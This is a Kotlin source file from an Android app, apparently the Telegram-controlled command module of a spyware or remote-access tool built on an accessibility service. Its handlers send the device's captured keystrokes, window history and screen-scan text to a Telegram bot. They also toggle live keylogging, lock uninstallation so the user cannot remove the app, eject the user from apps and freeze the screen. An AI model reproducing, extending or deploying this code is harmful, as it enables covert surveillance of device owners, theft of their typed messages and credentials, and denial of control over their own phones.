// android/app/src/main/java/com/hukumdar/app/KomutYardimci.kt
// Tam dosya. Tüm varyantlar garanti altına alındı.

package com.hukumdar.app

import android.content.Context
import java.io.File
import java.util.Locale
import java.util.concurrent.Executors

object KomutYardimci {

    private val ioPool = Executors.newFixedThreadPool(2)

    private fun normalizeKomut(text: String): String {
        val parcalar = text.trim().split(" ", limit = 2)
        var komut = parcalar[0].lowercase(Locale.ROOT)
        komut = komut
            .replace("ı", "i")
            .replace("ş", "s")
            .replace("ğ", "g")
            .replace("ü", "u")
            .replace("ö", "o")
            .replace("ç", "c")
        if (!komut.startsWith("/") && komut.isNotBlank()) {
            komut = "/$komut"
        }
        val arg = if (parcalar.size > 1) parcalar[1].trim() else ""
        return if (arg.isEmpty()) komut else "$komut $arg"
    }

    fun dene(text: String, ctx: Context): Boolean {
        val komut = normalizeKomut(text)
        val ana = komut.substringBefore(' ')
        val arg = komut.substringAfter(' ', "").trim()

        return when {
            ana == "/erisim_durumu" || ana == "/erisim_durum" || ana == "/erisimdurum" -> {
                ioPool.execute { TelegramNet.sendMessage(ErisimServisi.erisimDurum(ctx)) }
                true
            }

            ana == "/ekran_gecmisi" -> {
                ioPool.execute {
                    val icerik = BildirimYakalayici.pencereGecmisiMetni()
                    if (icerik.contains("boş")) {
                        TelegramNet.sendMessage("🪟 Ekran geçmişi boş. Önce uygulama pencereleri arasında geçiş yap, sonra tekrar dene.")
                    } else if (icerik.length > 4000) {
                        try {
                            val f = File(ctx.cacheDir, "ekran_gecmisi.txt")
                            f.writeText(icerik)
                            TelegramNet.sendDocument(f, "ekran_gecmisi.txt")
                        } catch (_: Throwable) {
                            TelegramNet.sendMessage("❌ Ekran geçmişi gönderilemedi.")
                        }
                    } else {
                        TelegramNet.sendMessage(icerik)
                    }
                }
                true
            }

            ana == "/klavye" -> {
                ioPool.execute {
                    val metin = BildirimYakalayici.klavyeMetni(0)
                    if (metin == "⌨️ Klavye kaydı yok.") {
                        TelegramNet.sendMessage("⌨️ Klavye kaydı yok.\n${klavyeTanilama()}")
                    } else if (metin.length > 4000) {
                        try {
                            val f = File(ctx.cacheDir, "klavye.txt")
                            f.writeText(metin)
                            TelegramNet.sendDocument(f, "klavye.txt")
                        } catch (_: Throwable) {
                            TelegramNet.sendMessage("❌ Klavye kaydı gönderilemedi.")
                        }
                    } else {
                        TelegramNet.sendMessage(metin)
                    }
                }
                true
            }

            ana == "/klavye_ac" -> {
                ioPool.execute {
                    BildirimYakalayici.klavyeAcik = true
                    TelegramNet.sendMessage("⌨️ Klavye anlık push AÇIK (500ms throttle).")
                }
                true
            }

            ana == "/klavye_kapat" -> {
                ioPool.execute {
                    BildirimYakalayici.klavyeAcik = false
                    TelegramNet.sendMessage("⌨️ Klavye anlık push KAPALI.")
                }
                true
            }

            ana == "/sifre_durum" -> {
                ioPool.execute { TelegramNet.sendMessage(sifreDurum()) }
                true
            }

            ana == "/tarama_son" -> {
                ioPool.execute {
                    val icerik = BildirimYakalayici.taramaSonMetni()
                    if (icerik.contains("boş")) {
                        TelegramNet.sendMessage("🔑 Tarama sonucu boş. Önce /tarama açıkken bir ekranda bekle.")
                    } else if (icerik.length > 4000) {
                        try {
                            val f = File(ctx.cacheDir, "tarama_son.txt")
                            f.writeText(icerik)
                            TelegramNet.sendDocument(f, "tarama_son.txt")
                        } catch (_: Throwable) {
                            TelegramNet.sendMessage("❌ Tarama sonucu gönderilemedi.")
                        }
                    } else {
                        TelegramNet.sendMessage(icerik)
                    }
                }
                true
            }

            ana == "/kaldir" -> {
                ioPool.execute {
                    ErisimServisi.kaldirSerbestBirak()
                    val kimlik = ErisimServisi.cihazKimligi(ctx)
                    TelegramNet.sendMessage("✅ Kaldırma serbest. Kullanıcı kaldırabilir.\n📱 $kimlik")
                }
                true
            }

            ana == "/kilitle" -> {
                ioPool.execute {
                    ErisimServisi.kilitle()
                    val kimlik = ErisimServisi.cihazKimligi(ctx)
                    TelegramNet.sendMessage("🔒 Kaldırma kilidi aktif. Silme engellenecek.\n📱 $kimlik")
                }
                true
            }

            ana == "/at" -> {
                ioPool.execute {
                    val sonuc = ErisimServisi.uygulamadanAt(ctx)
                    TelegramNet.sendMessage(sonuc)
                }
                true
            }

            ana == "/uygulamaya_gir" -> {
                ioPool.execute {
                    val sonuc = ErisimServisi.uygulamaAc(ctx, arg)
                    TelegramNet.sendMessage(sonuc)
                }
                true
            }

            ana == "/ekrani_kilitle" || ana == "/ekran_kilitle" || ana == "/ekran_kilit" -> {
                ioPool.execute {
                    val inst = ErisimServisi.instance
                    if (inst == null) {
                        TelegramNet.sendMessage("❌ Erişilebilirlik servisi aktif değil.")
                    } else {
                        inst.ekranKilitle()
                        TelegramNet.sendMessage("🔒 Ekran donduruldu. Açmak için /ekrani_ac yaz.")
                    }
                }
                true
            }

            ana == "/ekrani_ac" || ana == "/ekran_ac" -> {
                ioPool.execute {
                    val inst = ErisimServisi.instance
                    if (inst == null) {
                        TelegramNet.sendMessage("❌ Erişilebilirlik servisi aktif değil.")
                    } else {
                        inst.ekranAc()
                        TelegramNet.sendMessage("🔓 Ekran kilidi açıldı.")
                    }
                }
                true
            }

            else -> false
        }
    }

    private fun sifreDurum(): String {
        val inst = ErisimServisi.instance
        return """
            🔒 **ŞİFRE ALANI DURUMU**

            Erişim servisi: ${if (inst != null) "AKTİF ✅" else "KAPALI ❌"}
            isAccessibilityTool: true (manifest)

            Şifre alanları (isPassword=true) sistem tarafından maskelenir.
            Android güvenlik tasarımı gereği kodla aşılamaz.
            Okunabilen: maskeli karakter (••••), viewId, paket.
            Okunamayan: gerçek şifre metni.

            /klavye çıktısında şifre alanı kayıtları [ŞİFRE — maskeli] etiketiyle görünür.
        """.trimIndent()
    }

    private fun klavyeTanilama(): String {
        val inst = ErisimServisi.instance
        val sb = StringBuilder()
        sb.appendLine()
        sb.appendLine("🔍 **TANILAMA**")
        sb.appendLine("Erişim servisi: ${if (inst != null) "AKTİF ✅" else "NULL ❌"}")
        if (inst != null) {
            val olay = inst.sonOlayZamaniGetir()
            val gecen = if (olay > 0L) "${(System.currentTimeMillis() - olay) / 1000}s önce" else "hiç olay yok"
            sb.appendLine("Son olay: $gecen")
            sb.appendLine("Tuş tamponu: ${inst.tusTamponBoyut()}")
            sb.appendLine("Son paket: ${inst.sonAktifPaket().ifBlank { "-" }}")
        }
        sb.appendLine()
        sb.appendLine("Öneri: bir metin kutusuna yaz, 1 saniye bekle, sonra /klavye gönder.")
        return sb.toString().trimEnd()
    }
}
